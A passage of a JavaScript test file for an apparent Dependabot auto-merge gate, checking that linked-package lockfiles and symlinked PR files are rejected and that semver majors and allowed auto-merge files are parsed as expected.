      headPackageJson: basePackageJson,
      basePackageLock,
      headPackageLock: benignBundledLock,
    }).eligible,
    true,
  )

  const linkedLock = clone(basePackageLock)
  linkedLock.packages['node_modules/local-link'] = {
    resolved: 'packages/local-link',
    link: true,
  }
  const linkedRes = evaluateDependabotPr({
    repository: ALLOWED_REPOSITORY,
    headRepository: ALLOWED_REPOSITORY,
    actor: DEPENDABOT_LOGIN,
    prAuthor: DEPENDABOT_LOGIN,
    ecosystem: 'npm_and_yarn',
    updateType: 'version-update:semver-patch',
    dependencyNames: 'minimatch',
    changedFiles: ['package-lock.json'],
    basePackageJson,
    headPackageJson: basePackageJson,
    basePackageLock,
    headPackageLock: linkedLock,
  })
  assert.strictEqual(linkedRes.eligible, false)
  assert.strictEqual(linkedRes.category, 'lockfile-invalid')

  // 6. CLI rejects symlinked PR files (fail-closed)
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dependabot-gate-'))
  try {
    const baseDir = path.join(tmpDir, 'base')
    const headDir = path.join(tmpDir, 'head')
    fs.mkdirSync(baseDir)
    fs.mkdirSync(headDir)
    fs.copyFileSync(
      path.join(REPO_ROOT, 'package.json'),
      path.join(baseDir, 'package.json'),
    )
    fs.copyFileSync(
      path.join(REPO_ROOT, 'package-lock.json'),
      path.join(baseDir, 'package-lock.json'),
    )
    fs.copyFileSync(
      path.join(REPO_ROOT, 'package.json'),
      path.join(headDir, 'package.json'),
    )
    fs.symlinkSync(
      path.join(baseDir, 'package-lock.json'),
      path.join(headDir, 'package-lock.json'),
    )
    const filesTxt = path.join(tmpDir, 'files.txt')
    const ghOut = path.join(tmpDir, 'gh.out')
    fs.writeFileSync(filesTxt, 'package-lock.json\n', 'utf8')
    const stdout = execFileSync(
      process.execPath,
      [
        path.join(REPO_ROOT, 'scripts', 'check-dependabot-pr.mjs'),
        '--repo',
        ALLOWED_REPOSITORY,
        '--head-repo',
        ALLOWED_REPOSITORY,
        '--actor',
        DEPENDABOT_LOGIN,
        '--pr-author',
        DEPENDABOT_LOGIN,
        '--ecosystem',
        'npm_and_yarn',
        '--update-type',
        'version-update:semver-patch',
        '--dependency-names',
        'minimatch',
        '--files-file',
        filesTxt,
        '--base-dir',
        baseDir,
        '--head-dir',
        headDir,
        '--github-output',
        ghOut,
      ],
      { encoding: 'utf8' },
    )
    const cliResult = JSON.parse(stdout)
    assert.strictEqual(cliResult.eligible, false)
    assert.strictEqual(cliResult.category, 'gate-error')
    assert.ok(fs.readFileSync(ghOut, 'utf8').includes('eligible=false'))
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true })
  }

  assert.strictEqual(parseSemverMajor('^4.1.0'), 4)
  assert.strictEqual(parseSemverMajor('5.0.1-rc.1'), 5)
  assert.strictEqual(parseSemverMajor('4.1.0-rc.1+build.2'), 4)
  assert.strictEqual(parseSemverMajor('4.1.0-alpha || 5.0.0'), null)
  assert.strictEqual(parseSemverMajor('github:Start9Labs/lnd-startos#next'), null)
  assert.deepStrictEqual(ALLOWED_AUTO_MERGE_FILES, [
    'package.json',
    'package-lock.json',
    '.github/workflows/build.yml',
  ])
})
